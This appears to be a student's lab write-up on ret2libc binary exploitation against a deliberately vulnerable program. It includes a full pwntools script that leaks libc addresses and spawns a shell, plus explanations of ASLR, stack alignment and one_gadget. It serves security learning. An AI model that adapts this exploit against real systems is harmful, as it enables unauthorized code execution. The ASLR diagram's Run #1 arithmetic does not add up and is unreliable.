### Phase 5: Binary Exploitation II – Defeating Mitigations (ret2libc)

This repository documents my work for Phase 5 of the Cyber Security Researcher track. It covers bypassing modern binary mitigations (NX, ASLR), Return-Oriented Programming (ROP), memory information leaks, stack alignment requirements (`movaps`), `one_gadget` comparisons, and CTF/pwn.college lab writeups.

--------------------------------------------------------------------------------

#### Lab Exercises: Bypassing Mitigations (ret2libc)

##### Exercise 1: 2-Stage ret2libc Exploit (vuln / exploit.py)

In this exercise, I analyzed a C program (`vuln.c`) containing a stack buffer overflow vulnerability where no built-in `win()` function existed, and binary protections included **NX** (Non-Executable Stack) and **ASLR** (Address Space Layout Randomization).

###### Vulnerability Analysis
The target function `vulnerable()` reads up to 256 bytes into a 64-byte local stack buffer using `read(0, buffer, 256)`:
```c
void vulnerable(void) {
    char buffer[64];
    puts("Enter data:");
    read(0, buffer, 256);
    puts("Done.");
}
```
Because input length exceeds destination capacity, writing past 64 bytes overflows into adjacent stack memory, corrupting Saved RBP (8 bytes) and overwriting the Return Address (RIP) at offset 72.

###### Memory Layout & Mitigations
* **Buffer Size:** 64 bytes
* **Saved RBP:** 8 bytes
* **Total Offset to RIP:** 72 bytes
* **Mitigations Checked (`checksec`):**
  * **NX:** Enabled (Stack execution blocked)
  * **ASLR:** Enabled (Randomized `libc` base)
  * **Canary:** Disabled (`-fno-stack-protector`)
  * **PIE:** Disabled (`-no-pie` at `0x400000`)

###### Exploit Workflow & ROP Chain Construction
1. **Stage 1 – Memory Information Leak:**
   * **Target:** Expose the dynamic runtime address of `puts()` from the Global Offset Table (GOT).
   * **ROP Chain:** `pop_rdi` -> `elf.got["puts"]` -> `elf.plt["puts"]` -> `elf.symbols["main"]`.
   * **Execution:** Calls `puts(got["puts"])` to print the dynamic address of `puts()`, then returns cleanly to `main()` to await Stage 2 input without crashing.

2. **`libc` Base Calculation:**
   * Unpacked the 6-byte leaked address using `ljust(8, b"\x00")` and `u64()`.
   * Calculated `libc` base: `libc.address = leaked_puts - libc.symbols["puts"]`.
   * Dynamically resolved `system()` and `"/bin/sh"` string addresses.

3. **Stage 2 – Stack Alignment & Shell Execution:**
   * Prepended a `ret` gadget to enforce 16-byte stack alignment required by System V ABI / SSE instructions (`movaps`).
   * **ROP Chain:** `ret_gadget` -> `pop_rdi` -> `bin_sh_addr` -> `system_addr`.

###### Exploit Script (`exploit.py`)
```python
from pwn import *

elf = context.binary = ELF("./vuln")
libc = ELF("/usr/lib/x86_64-linux-gnu/libc.so.6")

OFFSET = 72

rop = ROP(elf)
pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address

# Stage 1: Leak puts() GOT address
payload1 = flat({
    OFFSET: [
        pop_rdi,
        elf.got["puts"],
        elf.plt["puts"],
        elf.symbols["main"],
    ]
})

io = process("./vuln")
io.recvuntil(b"Enter data:")
io.sendline(payload1)
io.recvuntil(b"Done.\n")

leaked_puts = u64(io.recvline().strip().ljust(8, b"\x00"))
log.info(f"Leaked puts address: {hex(leaked_puts)}")

libc.address = leaked_puts - libc.symbols["puts"]
log.info(f"libc base address: {hex(libc.address)}")

# Stage 2: Execute system("/bin/sh")
system_addr = libc.symbols["system"]
bin_sh_addr = next(libc.search(b"/bin/sh\x00"))
ret_gadget = rop.find_gadget(["ret"]).address

payload2 = flat({
    OFFSET: [
        ret_gadget,    # 16-byte alignment (movaps fix)
        pop_rdi,
        bin_sh_addr,
        system_addr,
    ]
})

io.recvuntil(b"Enter data:")
io.sendline(payload2)
io.interactive()
```

--------------------------------------------------------------------------------

##### Exercise 2: Why Information Leak is Mandatory (ASLR Analysis)

###### Technical Explanation
ASLR (Address Space Layout Randomization) randomizes the memory base addresses of shared libraries (`libc`), stack, and heap upon every execution. While the internal offsets between functions inside `libc` remain fixed, the base loading address changes unpredictably.

Attempting to hardcode a static `libc` address (e.g., guessing `0x7ffff7a0d310`) fails because on the subsequent execution, ASLR shifts the memory mapping (e.g., to `0x7f1234560000`). Executing an unmapped or misaligned hardcoded address causes an immediate process crash (`Segmentation fault / SIGSEGV`).

###### Memory Diagram: Dynamic Base vs Fixed Offset
```text
[ Execution Run #1 ]
+-------------------------+---------------------+-----------------------+
| libc Base Address       | puts Symbol Offset  | Dynamic puts Address  |
| 0x7ffff7800000          | + 0x84420           | = 0x7ffff7a0d310      |
+-------------------------+---------------------+-----------------------+

[ Execution Run #2 (ASLR Randomization) ]
+-------------------------+---------------------+-----------------------+
| libc Base Address       | puts Symbol Offset  | Dynamic puts Address  |
| 0x7f1234000000          | + 0x84420           | = 0x7f1234084420      |
+-------------------------+---------------------+-----------------------+

Hardcoded Target Address: 0x7ffff7a0d310  --->  Unmapped RAM ---> [ CRASH: SIGSEGV ]
Leaked Base Calculation : leaked_puts - offset  ---> Valid RAM  ---> [ EXPLOIT SUCCESS ]
```

--------------------------------------------------------------------------------

##### Exercise 3: Stack Alignment Analysis (`movaps` Crash)

###### Experiment & Observation
Removing the single `ret` gadget from Stage 2 resulted in an immediate crash (`Segmentation fault`) during the execution of `system()`, even though all register arguments (`RDI = "/bin/sh"`) were correctly populated.

###### Root Cause Analysis (System V ABI & SSE)
Under the 64-bit System V AMD64 ABI specification, functions compiled with SIMD/SSE instruction sets (such as `movaps` inside `glibc`'s `do_system`) require the stack pointer (`RSP`) to be aligned to a **16-byte boundary** (`RSP % 16 == 0`) before executing a `call` instruction.

When jumping directly via ROP gadgets (`pop rdi; ret` -> `system`), the pushed return address alters alignment to `16n + 8`. Executing `movaps` with an 8-byte misaligned `\$rsp` triggers a CPU General Protection Fault (`#GP`).

###### Remediation
Inserting a standalone `ret` gadget before `pop rdi` pops 8 bytes off the stack, shifting `\$rsp` from `16n + 8` back to `16n + 0`, satisfying the alignment requirement.

--------------------------------------------------------------------------------

##### Exercise 4: Exploit Variation – `one_gadget` vs `system("/bin/sh")`

###### Overview
`one_gadget` is a tool that locates positions inside `libc.so.6` that execute `execve("/bin/sh", rsp+X, environ)` using a single instruction jump, avoiding multi-gadget ROP chains.

###### Comparative Matrix
| Feature | Standard `ret2libc` (`system`) | `one_gadget` Approach |
| :--- | :--- | :--- |
| **Gadgets Required** | Requires `pop rdi; ret` + optional `ret` | Requires 0 gadgets (direct RIP jump) |
| **Argument Constraints** | Must locate or write `"/bin/sh"` string | Arguments implicitly derived from stack state |
| **Preconditions** | Stack 16-byte aligned (`movaps`) | Specific register/stack constraints (e.g., `[rsp+0x30] == NULL`) |
| **Reliability** | Highly reliable across different glibc builds | Depends on satisfying runtime register constraints |

--------------------------------------------------------------------------------

